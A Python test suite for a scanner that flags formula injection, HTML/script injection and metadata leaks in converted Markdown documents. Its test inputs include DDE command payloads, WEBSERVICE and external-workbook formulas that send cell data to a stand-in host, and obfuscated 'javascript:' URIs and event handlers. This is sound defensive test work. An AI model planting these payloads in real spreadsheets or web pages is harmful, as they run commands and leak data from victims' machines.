"""Tests for the Markdown document-conversion safety scanner.

Coverage, in order of safety importance:

1. Formula injection -- CRITICAL -- the canonical CSV/spreadsheet payload
   class. Detected at line-start AND inside Markdown table cells. Benign
   arithmetic and Markdown list markers must NOT trigger.
2. HTML / script injection -- HIGH -- the second most common carry-over
   from Word/PDF converters. Covers ``<script>``, ``javascript:`` hrefs,
   inline event handlers, and dangerous HTML staging tags.
3. Suspicious metadata comments -- MEDIUM -- author/revision/path leakage
   in HTML comments that survive Markdown conversion.
4. Default block_severity gate -- HIGH and above flip ``blocked``; callers
   can lower to CRITICAL (formula-only) or raise to LOW.
"""

from __future__ import annotations

import json

import pytest
from redact import Severity
from redact.sanitize_document import (
    DocumentScanResult,
    scan_document,
)


# --- Formula injection -------------------------------------------------------
class TestFormulaInjection:
    """CSV injection / CWE-1236: spreadsheet formula trigger at line or cell start."""

    def test_detects_formula_in_table_cell(self):
        """The firecrawl / anydoc output form: a Markdown table from Excel."""
        text = "| =cmd|'/c calc'!A0 | foo |\n| bar | baz |\n"
        r = scan_document(text)
        cats = [f.category for f in r.findings]
        assert "formula_injection" in cats
        assert r.blocked  # CRITICAL >= default HIGH
        f = next(f for f in r.findings if f.category == "formula_injection")
        assert f.severity == Severity.CRITICAL
        assert f.count == 1

    def test_detects_formula_at_line_start(self):
        text = "Some intro\n=cmd|/c calc!A0\nmore text\n"
        r = scan_document(text)
        assert any(f.category == "formula_injection" for f in r.findings), r.findings

    def test_detects_at_sign_trigger(self):
        """``@SUM(...)`` is the Excel/LibreOffice function-call prefix."""
        text = "Q1 totals\n@SUM(A1:A10)\nNotes\n"
        r = scan_document(text)
        assert any(f.category == "formula_injection" for f in r.findings), r.findings

    def test_detects_plus_minus_trigger(self):
        """``+`` and ``-`` are formula triggers (legacy Lotus 1-2-3) at line/cell start."""
        # Triggers must be at line start or after a table pipe; inline arithmetic
        # like "Cell A1: +1+1" is NOT a formula trigger (see test_does_not_trigger_*)
        text = "+HYPERLINK(\"http://evil.example\")\n-2+3+cmd|' /C calc'!A0\n"
        r = scan_document(text)
        f = next(f for f in r.findings if f.category == "formula_injection")
        assert f.count == 2

    @pytest.mark.parametrize(
        "text",
        [
            '="x"&SUM(1)',
            "='a'!A1&SUM(1)",
            "=-SUM(1)",
            "= SUM(1)",
            "=+SUM(1)",
            "=_xlfn.SUM(1)",
            "={1}&SUM(1)",
            "| =@SUM(1) |",
            '+"x"&SUM(1)',
            "--SUM(1)",
        ],
    )
    def test_detects_formula_with_non_alphanumeric_start(self, text):
        r = scan_document(text)
        assert r.blocked
        assert [f.category for f in r.findings] == ["formula_injection"]

    @pytest.mark.parametrize("trigger", ["=", "+", "-", "@"])
    @pytest.mark.parametrize("template", ["{formula}", "| value | {formula} |"])
    def test_detects_bracket_led_workbook_reference(self, trigger, template):
        text = template.format(formula=f"{trigger}[example.xlsx]Sheet1!A1")
        r = scan_document(text)
        assert r.blocked
        assert [f.category for f in r.findings] == ["formula_injection"]
        assert r.findings[0].count == 1

    @pytest.mark.parametrize("trigger", ["+", "-", "@", "= "])
    @pytest.mark.parametrize("template", ["{text}", "| value | {text} |"])
    def test_does_not_trigger_on_bracket_links_with_parentheses(
        self, trigger, template
    ):
        text = template.format(text=f"{trigger}[Python](docs/Python_(language).md)")
        r = scan_document(text)
        assert r.findings == []
        assert not r.blocked

    @pytest.mark.parametrize(
        "text",
        [
            "== heading ==",
            "=====",
            "=-=-=-=-=-=",
            "=+=+=+=+",
            "| =-=-=- | =+=+=+ |",
            "--- | ---",
            "-- signature",
            "+-5",
            "- parse_args()",
            "+ parse_args()",
            "| = | =    |",
            "= 65536 tokens",
            "= required asset names and signatures",
            "= trial completed",
        ],
    )
    def test_does_not_trigger_on_markdown_punctuation(self, text):
        r = scan_document(text)
        assert r.findings == []
        assert not r.blocked

    @pytest.mark.parametrize(
        "text",
        [
            "| -2+3+cmd|' /C calc'!A0 | x |",
            "| -cmd\\|'/c calc'!A0 |",
            "| -cmd |' /C calc'!A0 |",
            "| -cmd|' /C calc'!'' |",
            "| +cmd|' /C calc'!A |",
            "-MSEXCEL|'\\..\\..\\Windows\\System32\\cmd.exe /c calc'!''",
            "| @SUM(1)| x |",
            '| +HYPERLINK("http://evil.example") |',
            "| @SUM(1+9)*cmd|' /C calc'!A0 |",
            '-(WEBSERVICE("http://evil.example"))',
            # A pipe inside a string literal must not end the scan early.
            '| +0&"\\|"&WEBSERVICE("http://evil.example/?d="&A1) |',
            '+0&"|"&WEBSERVICE("http://evil.example/?d="&A1)',
            '+1 + HYPERLINK("http://evil.example")',
            # A stray quote in an earlier cell must not shift the pairing.
            "| 5\" screen | -cmd|' /C calc & rem \"'!A0 |",
            '| 5" screen | +0&"|"&WEBSERVICE("http://evil.example") |',
            # Excel strings have no backslash escape.
            '+0&"C:\\"&"|"&WEBSERVICE("http://evil.example")',
            # A quote inside a sheet name is not a string quote.
            '-1-\'a"b\'!A1&"|"&WEBSERVICE("http://evil.example")',
            "-1-'a\"b'!A1+cmd|' \"'!A0",
            # An apostrophe in a sheet name is written twice.
            "-1-'\"a''b'!A1+cmd|' \"'!A0",
            # A reference to another workbook is fetched without any call.
            "+0+'\\\\evil.example\\share\\[b.xlsx]S'!A1",
            "| -1+'\\\\evil.example\\s\\[x.xlsx]Q'!A1 |",
            "+0+'\\\\evil.example\\s\\it''s.xlsx'!Total",
            "+0+'http://evil.example/[b.xlsx]S'!A1",
            "+0+'http://evil.example/b.ods'#$Sheet1.A1",
            "+0+[b.xlsx]Sheet1!$A$1",
            # A range operator is not one of the arithmetic operators.
            '+A1:INDIRECT("http://evil.example")',
            '+A1 INDIRECT("http://evil.example")',
            # A space before the bracket of a function that reaches outside.
            '+HYPERLINK ("http://evil.example","x")',
            '| -webservice  ("http://evil.example") |',
            '| @IMPORTXML ("http://evil.example","//a") |',
            '+1+_xlfn.WEBSERVICE ("http://evil.example")',
            '+IF (1,HYPERLINK ("http://evil.example"))',
            '+IF (1; WEBSERVICE("http://evil.example"))',
        ],
    )
    def test_detects_signed_payloads(self, text):
        """``+``/``-``/``@`` cells carrying a function call or DDE still block."""
        r = scan_document(text)
        assert r.blocked
        assert [f.category for f in r.findings] == ["formula_injection"]

    @pytest.mark.parametrize(
        "text",
        [
            # gptme/gptme-contrib#4106: numeric deltas in a Markdown table.
            "| Metric | Delta |\n| --- | --- |\n| Latency | -5ms |\n| Users | +12 |",
            "@alice please review this PR",
            "| @bob (lead) | +1-555-0100 |",
            "| -5ms(avg) | +3% |",
            "| -5ms| wow! |",
            '| 5" screen | -5ms | 7" see parse(1) |',
            "| -status | Warning! |",
            "| -foo | a != b |",
            "@alice please check parse_args() before merging",
            "@alice foo (bar)",
            "@alice it's in 'src/redact' [docs](a/b) now!",
            "| -5ms | '\\\\host\\share\\b.xlsx'!A1 |",
            "+1 'a'!",
            "| -count (old) | +sum (all) |",
            "| -5ms | HYPERLINK (docs) |",
            "@alice the HYPERLINK (docs) are stale",
            "| Latency | -5ms | see parse() |",
            # A call in a later cell of the row is not part of the signed cell.
            "| Latency | -5ms | see git-log(1) |",
            "| Perf | +12% | O(n*log(n)) |",
            "| -3 | docs/setup(old) |",
            "| -logo | ![logo](logo.png) |",
            "-[Checklist item](tasks.md)",
            "+[Added](changelog.md)",
            "@[alice](people.md)",
            "| -[Checklist item](tasks.md) | +[Added](changelog.md) |",
            # Pure arithmetic evaluates to a number; nothing executes.
            "+1+1\n-2+3\n",
        ],
    )
    def test_does_not_trigger_on_signed_numbers_or_mentions(self, text):
        """Signed numbers, arithmetic and @mentions are not injection (#4106)."""
        r = scan_document(text)
        assert r.findings == [], r.findings
        assert not r.blocked

    def test_does_not_trigger_on_arithmetic(self):
        """Inline arithmetic like ``- 5 + 3`` is benign prose."""
        text = "Math: - 5 + 3 = -2\nResult: +5 units\n"
        r = scan_document(text)
        assert (
            r.findings == []
        ), f"arithmetic prose should not trigger formula_injection, got {r.findings}"

    def test_does_not_trigger_on_markdown_list(self):
        """Markdown list items ``- foo`` are not formula triggers."""
        text = "- item one\n- item two\n- item three\n"
        r = scan_document(text)
        assert r.findings == [], f"markdown list should not trigger, got {r.findings}"

    def test_does_not_trigger_on_equals_in_text(self):
        """A bare ``=`` sign in prose (e.g. ``x = 5``) is not injection."""
        text = "We have x = 5 and y = 10, so x + y = 15.\n"
        r = scan_document(text)
        assert r.findings == [], f"prose equation should not trigger, got {r.findings}"

    def test_multiple_formulas_counted(self):
        text = (
            "Table from Excel:\n"
            "| =cmd|'calc'!A0 | foo |\n"
            "| @SUM(A:A) | bar |\n"
            "| +1+cmd|' /C calc'!A0 | baz |\n"
            "\nMore:\n"
            "- note one\n"
        )
        r = scan_document(text)
        f = next(f_ for f_ in r.findings if f_.category == "formula_injection")
        # 3 formula triggers in cells; the leading "- note one" prose
        # line does NOT trigger.
        assert f.count == 3


# --- HTML / script injection -------------------------------------------------
class TestHtmlScriptInjection:
    """Markdown passthrough HTML / event handlers / dangerous URI schemes."""

    def test_detects_script_tag(self):
        text = "Body text\n<script>alert(1)</script>\n"
        r = scan_document(text)
        assert any(f.category == "html_script" for f in r.findings), r.findings
        assert r.blocked

    def test_detects_iframe_tag(self):
        text = '<iframe src="https://evil.example.com"></iframe>\n'
        r = scan_document(text)
        assert any(f.category == "html_script" for f in r.findings), r.findings

    def test_detects_javascript_in_markdown_link(self):
        """Markdown link ``[text](javascript:...)`` is the firecrawl output form."""
        text = "[click](javascript:alert(1))\n"
        r = scan_document(text)
        assert any(f.category == "html_script" for f in r.findings), r.findings

    def test_detects_javascript_in_html_attribute(self):
        text = '<a href="javascript:alert(1)">click</a>\n'
        r = scan_document(text)
        assert any(f.category == "html_script" for f in r.findings), r.findings

    @pytest.mark.parametrize(
        "value",
        [
            "java&#x73;cript:alert(1)",
            "jav&#97;script:alert(1)",
            "javascript&#58;alert(1)",
            "javascript&colon;alert(1)",
            "&#32;&#9;JaVaScRiPt&#x3a;alert(1)",
            "java&#x09;script:alert(1)",
            "java&NewLine;script:alert(1)",
            "&#x01; javascript&colon;alert(1)",
            "vb&#115;cript&#58;msgbox(1)",
            "d&#97;ta&colon;text/html,payload",
        ],
    )
    @pytest.mark.parametrize(
        "attribute", ["href", "src", "action", "formaction", "xlink:href"]
    )
    @pytest.mark.parametrize("quote", ['"', "'", ""])
    def test_detects_encoded_html_attribute_scheme(self, value, attribute, quote):
        # Encode literal spaces for the unquoted form; HTML decodes them
        # only after tokenizing the attribute value.
        if not quote:
            value = value.replace(" ", "&#32;")
        text = f"<a {attribute}={quote}{value}{quote}>click</a>"
        snapshot = text
        result = scan_document(text)
        finding = next(f for f in result.findings if f.category == "html_script")
        assert finding.severity == Severity.HIGH
        assert finding.count == 1
        assert result.blocked
        assert result.input_chars == len(text)
        assert text == snapshot

    @pytest.mark.parametrize("quote", ['"', "'"])
    def test_detects_literal_whitespace_in_quoted_scheme(self, quote):
        text = f"<a href={quote} \tjava\t\r\nscript:alert(1){quote}>click</a>"
        result = scan_document(text)
        assert result.blocked
        assert result.findings[0].category == "html_script"
        assert result.findings[0].count == 1

    def test_counts_encoded_and_plain_attributes_once_each(self):
        text = (
            '<a href="java&#x73;cript&colon;alert(1)">encoded</a>'
            '<a href="javascript:alert(2)">plain</a>'
        )
        result = scan_document(text)
        assert result.findings[0].category == "html_script"
        assert result.findings[0].count == 2

    @pytest.mark.parametrize(
        "text",
        [
            "&lt;script&gt;alert(1)&lt;/script&gt;",
            '&lt;a href="javascript:alert(1)"&gt;example&lt;/a&gt;',
            '&lt;a href="java&#x73;cript&colon;alert(1)"&gt;example&lt;/a&gt;',
            '<p title="&lt;script&gt;alert(1)&lt;/script&gt;">Example</p>',
            '<a href="https://example.com/?x=1&amp;y=2">safe</a>',
            '<a href="java&amp;#x73;cript:alert(1)">not recursively decoded</a>',
        ],
    )
    def test_escaped_html_prose_stays_clean(self, text):
        result = scan_document(text)
        assert result.findings == []
        assert not result.blocked
        assert result.input_chars == len(text)

    def test_detects_vbscript_scheme(self):
        text = "<a href='vbscript:msgbox(1)'>x</a>\n"
        r = scan_document(text)
        assert any(f.category == "html_script" for f in r.findings), r.findings

    def test_detects_onerror_handler(self):
        text = "<img src=x onerror=alert(1)>\n"
        r = scan_document(text)
        assert any(f.category == "html_script" for f in r.findings), r.findings

    def test_detects_onclick_handler(self):
        text = '<button onclick="evil()">Click</button>\n'
        r = scan_document(text)
        assert any(f.category == "html_script" for f in r.findings), r.findings

    def test_detects_dangerous_meta_tag(self):
        """``<meta http-equiv=refresh>`` is a redirect hijack vector."""
        text = '<meta http-equiv="refresh" content="0;url=https://evil">\n'
        r = scan_document(text)
        assert any(f.category == "html_script" for f in r.findings), r.findings

    def test_does_not_trigger_on_safe_markdown_link(self):
        """Normal Markdown links to https URLs are safe."""
        text = (
            "[example](https://example.com)\n"
            "[github](https://github.com/x)\n"
            "[empty](https://x.org/path?q=1)\n"
        )
        r = scan_document(text)
        assert (
            r.findings == []
        ), f"safe markdown links should not trigger, got {r.findings}"


# --- Suspicious metadata -----------------------------------------------------
class TestMetadataLeak:
    """HTML comments carrying author / revision / path information."""

    def test_detects_author_metadata(self):
        text = "Body\n<!-- author: jane.doe@corp.example -->\nMore\n"
        r = scan_document(text)
        assert any(f.category == "metadata_leak" for f in r.findings), r.findings
        f = next(f_ for f_ in r.findings if f_.category == "metadata_leak")
        assert f.severity == Severity.MEDIUM

    def test_detects_revision_metadata(self):
        text = "<!-- Revision: 17, last modified 2024-01-01 by admin -->\n"
        r = scan_document(text)
        assert any(f.category == "metadata_leak" for f in r.findings), r.findings

    def test_detects_filename_metadata(self):
        text = "<!-- filename: quarterly-report.docx, owner: finance -->\n"
        r = scan_document(text)
        assert any(f.category == "metadata_leak" for f in r.findings), r.findings

    def test_does_not_trigger_on_plain_comment(self):
        """HTML comments without leak keywords are not flagged."""
        text = (
            "<!-- TODO: refactor this section -->\n"
            "<!-- note: see also the appendix -->\n"
        )
        r = scan_document(text)
        assert (
            r.findings == []
        ), f"plain HTML comments should not trigger, got {r.findings}"

    def test_counts_multiple_metadata_comments(self):
        text = (
            "<!-- author: a -->\n"
            "<!-- revision: 2 -->\n"
            "<!-- TODO: nothing -->\n"
            "<!-- filename: x -->\n"
        )
        r = scan_document(text)
        f = next(f_ for f_ in r.findings if f_.category == "metadata_leak")
        assert f.count == 3  # TODO comment is benign


# --- Severity gating and ordering --------------------------------------------
class TestSeverityGate:
    """Default block_severity, ordering, and caller's threshold overrides."""

    def test_default_blocks_at_high_or_above(self):
        """``block_severity`` defaults to HIGH: formula + HTML block."""
        text = "Some prose\n| =cmd|'calc'!A0 | foo |\n<script>alert(1)</script>\n"
        r = scan_document(text)
        assert r.blocked

    def test_critical_threshold_only_blocks_formula(self):
        """CRITICAL threshold: only formula triggers the block flag."""
        text = "<script>alert(1)</script>\n"
        r = scan_document(text, block_severity=Severity.CRITICAL)
        assert any(f.category == "html_script" for f in r.findings)
        assert not r.blocked  # HIGH < CRITICAL

    def test_low_threshold_blocks_even_metadata(self):
        """LOW threshold: even MEDIUM metadata flips blocked."""
        text = "<!-- author: x -->\n"
        r = scan_document(text, block_severity=Severity.LOW)
        assert any(f.category == "metadata_leak" for f in r.findings)
        assert r.blocked

    def test_findings_ordered_by_severity_descending(self):
        """Formula (CRITICAL) > HTML (HIGH) > metadata (MEDIUM)."""
        text = "<!-- author: x -->\n<script>alert(1)</script>\n| =cmd|'x'!A0 | foo |\n"
        r = scan_document(text)
        severities = [int(f.severity) for f in r.findings]
        assert severities == sorted(
            severities, reverse=True
        ), f"findings should be severity-descending, got {severities}"
        assert [f.category for f in r.findings] == [
            "formula_injection",
            "html_script",
            "metadata_leak",
        ]

    def test_clean_document_returns_empty(self):
        text = (
            "# Title\n\n"
            "Some prose about quarterly results.\n\n"
            "- item one\n"
            "- item two\n\n"
            "[ok](https://example.com)\n"
        )
        r = scan_document(text)
        assert r.findings == []
        assert not r.blocked
        assert r.input_chars == len(text)


# --- Result envelope ---------------------------------------------------------
class TestDocumentScanResult:
    """Typed result shape and JSON serialization."""

    def test_to_dict_shape(self):
        text = "| =cmd|'x'!A0 | foo |\n"
        r = scan_document(text)
        d = r.to_dict()
        assert d["blocked"] is True
        assert d["input_chars"] == len(text)
        assert isinstance(d["findings"], list)
        f = d["findings"][0]
        assert set(f.keys()) == {"category", "severity", "count", "preview"}

    def test_to_dict_serializes_to_json(self):
        text = "| =cmd|'x'!A0 | foo |\n"
        r = scan_document(text)
        # Round-trip via json.loads to confirm serializable.
        parsed = json.loads(json.dumps(r.to_dict()))
        assert parsed["blocked"] is True
        assert parsed["findings"][0]["category"] == "formula_injection"

    def test_empty_input(self):
        r = scan_document("")
        assert r.findings == []
        assert r.input_chars == 0
        assert not r.blocked
        assert isinstance(r, DocumentScanResult)


# --- Regression: existing tests still pass ----------------------------------
def test_does_not_modify_input():
    """Scanner is detection-only; text must not be mutated."""
    text = "| =cmd|'calc'!A0 | foo |\n<script>alert(1)</script>\n"
    snapshot = text
    scan_document(text)
    assert text == snapshot


class TestSanitizeDocCliEncodingFailClosed:
    """CLI sanitize-doc must refuse UTF-16 / NUL-byte inputs fail-closed (#3424)."""

    def test_utf16le_formula_file_refused(self, tmp_path, capsys):
        from redact.cli import main

        payload = '=HYPERLINK("http://evil.example", "click")\n'
        p_utf8 = tmp_path / "formula_utf8.md"
        p_utf16 = tmp_path / "formula_utf16le.md"
        p_utf8.write_bytes(payload.encode("utf-8"))
        p_utf16.write_bytes(payload.encode("utf-16-le"))

        assert main(["sanitize-doc", str(p_utf8)]) == 2
        capsys.readouterr()

        assert main(["sanitize-doc", str(p_utf16)]) == 2
        err = capsys.readouterr().err
        assert "NUL bytes" in err

    def test_utf16le_formula_stdin_refused(self, monkeypatch, capsys):
        import io

        from redact.cli import main

        payload = '=HYPERLINK("http://evil.example", "click")\n'.encode("utf-16-le")
        fake_stdin = io.TextIOWrapper(io.BytesIO(payload), encoding="utf-8")
        monkeypatch.setattr("sys.stdin", fake_stdin)

        assert main(["sanitize-doc", "-"]) == 2
        err = capsys.readouterr().err
        assert "NUL bytes" in err

    def test_utf16_bom_file_refused(self, tmp_path, capsys):
        from redact.cli import main

        p_bom = tmp_path / "formula_utf16_bom.md"
        p_bom.write_bytes('=HYPERLINK("http://evil.example", "x")\n'.encode("utf-16"))

        assert main(["sanitize-doc", str(p_bom)]) == 2
        err = capsys.readouterr().err
        assert "not valid UTF-8" in err

    def test_json_refusal_still_prints_blocked_report(self, tmp_path, capsys):
        from redact.cli import main

        p = tmp_path / "formula_utf16le.md"
        p.write_bytes('=HYPERLINK("http://evil.example", "x")\n'.encode("utf-16-le"))

        assert main(["sanitize-doc", "--json", str(p)]) == 2
        out, err = capsys.readouterr()
        assert "NUL bytes" in err
        report = json.loads(out)
        assert report["blocked"] is True
        assert report["findings"] == []

    def test_json_refusal_on_utf16_bom_file(self, tmp_path, capsys):
        from redact.cli import main

        p = tmp_path / "formula_utf16_bom.md"
        p.write_bytes('=HYPERLINK("http://evil.example", "x")\n'.encode("utf-16"))

        assert main(["sanitize-doc", "--json", str(p)]) == 2
        assert json.loads(capsys.readouterr().out)["blocked"] is True


class TestRedactCliJsonRefusal:
    """`redact --json` must keep the stdout contract when input is refused."""

    def test_json_refusal_on_utf16le_prints_blocked_report(self, tmp_path, capsys):
        from redact.cli import main

        p = tmp_path / "secret_utf16le.txt"
        p.write_bytes("api_key = sk-test-1234567890abcdef\n".encode("utf-16-le"))

        assert main(["--json", str(p)]) == 2
        out, err = capsys.readouterr()
        assert "NUL bytes" in err
        report = json.loads(out)
        assert report["blocked"] is True
        assert report["findings"] == []

    def test_json_refusal_on_utf16_bom_prints_blocked_report(self, tmp_path, capsys):
        from redact.cli import main

        p = tmp_path / "secret_utf16_bom.txt"
        p.write_bytes("api_key = sk-test-1234567890abcdef\n".encode("utf-16"))

        assert main(["--json", str(p)]) == 2
        assert json.loads(capsys.readouterr().out)["blocked"] is True
